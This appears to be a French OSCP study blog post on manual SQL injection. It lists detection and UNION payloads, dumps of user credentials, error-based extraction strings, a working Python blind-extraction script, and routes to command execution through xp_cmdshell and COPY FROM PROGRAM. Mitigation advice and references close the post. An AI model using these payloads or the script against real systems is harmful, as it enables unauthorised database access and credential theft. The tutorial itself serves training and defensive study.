---
lang: fr
title: "Injection SQL à la main, de la détection aux données"
permalink: /posts/sql-injection-by-hand/
date: 2026-12-27 09:10:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, sqli, databases]
description: "Détecter, identifier la base, choisir entre UNION, erreurs et extraction à l'aveugle, et savoir quand une requête mène à l'exécution de commandes."
---

## Quand l'utiliser

Sur toute entrée qui peut finir dans une requête : paramètres d'URL et de formulaire, mais aussi cookies, en-têtes journalisés et champs JSON. Le faire à la main montre à quoi ressemble la requête, et c'est ce qu'il faut savoir quand un outil ne trouve rien.

## Commandes rapides

Détection. Comparez les réponses, leur longueur et leur durée :

```text
'
' AND 1=1-- -
' AND 1=2-- -
' AND SLEEP(5)-- -
'; WAITFOR DELAY '0:0:5'-- -
' AND 1=(SELECT 1 FROM pg_sleep(5))-- -
```

Deux pages différentes pour `1=1` et `1=2` prouvent mieux l'injection qu'un message d'erreur.

Quand les résultats s'affichent, comptez les colonnes, puis trouvez celle qui apparaît dans la page :

```text
' ORDER BY 3-- -
' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT NULL,'mark',NULL-- -
' UNION SELECT NULL,version(),NULL-- -
```

Listez ensuite les tables, les colonnes et les données. MySQL et MariaDB :

```text
' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT NULL,GROUP_CONCAT(username,':',password),NULL FROM users-- -
```

## Comment ça marche

### Identifier d'abord la base

| Base | Version | Concaténation | Tables |
|---|---|---|---|
| MySQL, MariaDB | `@@version` | `CONCAT(a,b)` | `information_schema.tables` |
| SQL Server | `@@version` | `a+b` | `information_schema.tables` |
| PostgreSQL | `version()` | `a||b` | `information_schema.tables` |
| Oracle | `banner` dans `v$version` | `a||b` | `all_tables` |
| SQLite | `sqlite_version()` | `a||b` | `sqlite_master` |

Oracle exige une table dans chaque `SELECT` : ajoutez `FROM dual`.

### Choisir l'extraction

- **UNION** quand la page affiche les résultats de la requête. Le nombre de colonnes doit correspondre, et les types aussi : gardez `NULL` partout sauf dans la colonne de texte.
- **Erreurs** quand la page affiche les erreurs de la base mais pas les résultats. La valeur sort dans le message. Dans l'ordre, MySQL, SQL Server et PostgreSQL :

```text
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))-- -
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT version()) AS int)-- -
```

- **Booléen** quand seul un détail de la page change. Ce script trouve chaque caractère en sept questions au lieu d'essayer tout l'alphabet. Adaptez l'URL, le guillemet et le texte qui marque une réponse vraie :

```python
import requests

URL = "http://10.10.10.10/item.php"
QUERY = "SELECT database()"

def is_true(condition):
    r = requests.get(URL, params={"id": f"1' AND ({condition})-- -"})
    return "In stock" in r.text

out = ""
while True:
    low, high = 0, 127
    while low < high:
        mid = (low + high) // 2
        if is_true(f"ASCII(SUBSTRING(({QUERY}),{len(out)+1},1))>{mid}"):
            low = mid + 1
        else:
            high = mid
    if low == 0:
        break
    out += chr(low)
    print(out)
```

- **Temps** quand rien ne change. Même logique, avec un délai comme réponse. À garder pour la fin : c'est lent et sensible au réseau.

### De la requête au système

Cela dépend des droits du compte de base de données, pas de l'injection elle-même :

- **MySQL** : lire et écrire des fichiers demande le privilège `FILE` et un `secure_file_priv` permissif. L'écriture demande aussi un dossier web modifiable par le compte de la base.
- **SQL Server** : `xp_cmdshell` demande `sysadmin`. Voir [la note sur SQL Server](/posts/mssql-from-login-to-command-execution/).
- **PostgreSQL** : `COPY ... FROM PROGRAM` demande un superutilisateur ou le rôle `pg_execute_server_program`.

Le résultat le plus courant reste plus simple : des hashs de mots de passe, puis le même mot de passe sur un autre service.

## Erreurs fréquentes

- **`--` sans espace.** MySQL en exige un, et les URL suppriment les espaces finaux. `-- -` évite les deux problèmes.
- **`OR 1=1` n'importe où.** Dans un `UPDATE` ou un `DELETE`, il touche toutes les lignes. Préférez `AND` pour la détection.
- **Un guillemet sur un paramètre numérique.** `id=1 AND 1=2` n'en a pas besoin.
- **Ne tester que le paramètre visible.** Une valeur enregistrée maintenant peut être injectée plus tard, sur une autre page.

## Détection et atténuation

- Utiliser des requêtes paramétrées partout. Pour les noms de tables ou de colonnes, qui ne peuvent pas être des paramètres, utiliser une liste de valeurs autorisées.
- Ne donner au compte de l'application que les droits nécessaires : ni `FILE`, ni `sysadmin`, ni superutilisateur.
- Journaliser les erreurs de la base, et montrer une page générique à l'utilisateur.
- Surveiller les séries d'erreurs SQL, `information_schema` dans les requêtes applicatives, et les requêtes au délai régulier.

## Références

- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [PortSwigger : SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
- [CWE-89 : SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
